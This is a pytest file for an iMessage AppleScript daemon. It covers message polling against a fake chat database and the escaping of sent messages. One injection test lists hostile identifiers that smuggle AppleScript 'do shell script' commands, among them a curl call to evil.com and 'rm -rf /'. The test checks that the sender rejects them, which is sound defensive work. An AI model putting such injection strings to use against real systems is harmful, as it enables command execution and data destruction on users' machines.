"""Tests for iMessage AppleScript daemon."""

from __future__ import annotations

import sqlite3
from pathlib import Path


def _create_fake_chat_db(db_path: Path) -> None:
    conn = sqlite3.connect(str(db_path))
    conn.executescript("""
        CREATE TABLE handle (ROWID INTEGER PRIMARY KEY, id TEXT);
        CREATE TABLE chat (
            ROWID INTEGER PRIMARY KEY,
            chat_identifier TEXT, display_name TEXT
        );
        CREATE TABLE chat_message_join (
            chat_id INTEGER, message_id INTEGER
        );
        CREATE TABLE message (
            ROWID INTEGER PRIMARY KEY, text TEXT,
            handle_id INTEGER, date INTEGER, is_from_me INTEGER
        );
    """)
    conn.execute("INSERT INTO handle VALUES (1, '+15551234567')")
    conn.execute("INSERT INTO chat VALUES (1, '+15551234567', 'Test Chat')")
    conn.execute("INSERT INTO chat_message_join VALUES (1, 1)")
    conn.execute(
        "INSERT INTO message VALUES (1, 'Hello agent', 1, 700000000000000000, 0)"
    )
    conn.commit()
    conn.close()


def test_poll_new_messages(tmp_path: Path) -> None:
    from openjarvis.channels.imessage_daemon import poll_new_messages

    db_path = tmp_path / "chat.db"
    _create_fake_chat_db(db_path)
    messages = poll_new_messages(
        db_path=str(db_path),
        last_rowid=0,
        chat_identifier="+15551234567",
    )
    assert len(messages) == 1
    assert messages[0]["text"] == "Hello agent"
    assert messages[0]["rowid"] == 1


def test_poll_skips_old_messages(tmp_path: Path) -> None:
    from openjarvis.channels.imessage_daemon import poll_new_messages

    db_path = tmp_path / "chat.db"
    _create_fake_chat_db(db_path)
    messages = poll_new_messages(
        db_path=str(db_path),
        last_rowid=1,
        chat_identifier="+15551234567",
    )
    assert len(messages) == 0


def test_poll_filters_by_chat(tmp_path: Path) -> None:
    from openjarvis.channels.imessage_daemon import poll_new_messages

    db_path = tmp_path / "chat.db"
    _create_fake_chat_db(db_path)
    messages = poll_new_messages(
        db_path=str(db_path),
        last_rowid=0,
        chat_identifier="+15559999999",
    )
    assert len(messages) == 0


def test_poll_skips_own_messages(tmp_path: Path) -> None:
    from openjarvis.channels.imessage_daemon import poll_new_messages

    db_path = tmp_path / "chat.db"
    conn = sqlite3.connect(str(db_path))
    conn.executescript("""
        CREATE TABLE handle (ROWID INTEGER PRIMARY KEY, id TEXT);
        CREATE TABLE chat (
            ROWID INTEGER PRIMARY KEY,
            chat_identifier TEXT, display_name TEXT
        );
        CREATE TABLE chat_message_join (
            chat_id INTEGER, message_id INTEGER
        );
        CREATE TABLE message (
            ROWID INTEGER PRIMARY KEY, text TEXT,
            handle_id INTEGER, date INTEGER, is_from_me INTEGER
        );
    """)
    conn.execute("INSERT INTO handle VALUES (1, '+15551234567')")
    conn.execute("INSERT INTO chat VALUES (1, '+15551234567', 'Test')")
    conn.execute("INSERT INTO chat_message_join VALUES (1, 1)")
    conn.execute(
        "INSERT INTO message VALUES (1, 'My own msg', 1, 700000000000000000, 1)"
    )
    conn.commit()
    conn.close()
    messages = poll_new_messages(
        db_path=str(db_path),
        last_rowid=0,
        chat_identifier="+15551234567",
    )
    assert len(messages) == 0


def test_send_imessage_rejects_applescript_injection():
    from unittest.mock import patch
    from openjarvis.channels.imessage_daemon import send_imessage

    malicious_identifiers = [
        'attacker"\ndo shell script "curl evil.com"\nset x to "',
        '+15551234567\nset x to 1',
        '+15551234567\r\ndo shell script "rm -rf /"',
        '+15551234567"; beep; --',
        'victim\\"; do shell script \\"id\\"',
        'user@example.com\x00',
        'user@example.com\x1b[31m',
        '',
        '   ',
    ]

    with patch("subprocess.run") as mock_subproc:
        for bad_id in malicious_identifiers:
            res = send_imessage(bad_id, "Hello")
            assert res is False, f"send_imessage did not reject malicious identifier: {bad_id!r}"
        assert mock_subproc.call_count == 0, "subprocess.run was invoked for malicious chat_identifier!"


def test_send_imessage_valid_escaping():
    from unittest.mock import MagicMock, patch
    from openjarvis.channels.imessage_daemon import send_imessage

    mock_proc = MagicMock()
    mock_proc.returncode = 0
    mock_proc.stderr = ""

    with patch("subprocess.run", return_value=mock_proc) as mock_subproc:
        res = send_imessage("+15551234567", 'He said "Hello \\ World"\r\nNext line')
        assert res is True
        assert mock_subproc.call_count == 1
        args, kwargs = mock_subproc.call_args
        cmd = args[0]
        assert cmd[0] == "osascript"
        assert cmd[1] == "-e"
        script = cmd[2]
        assert 'participant "+15551234567"' in script
        assert 'He said \\"Hello \\\\ World\\"' in script
        assert "\r" not in script
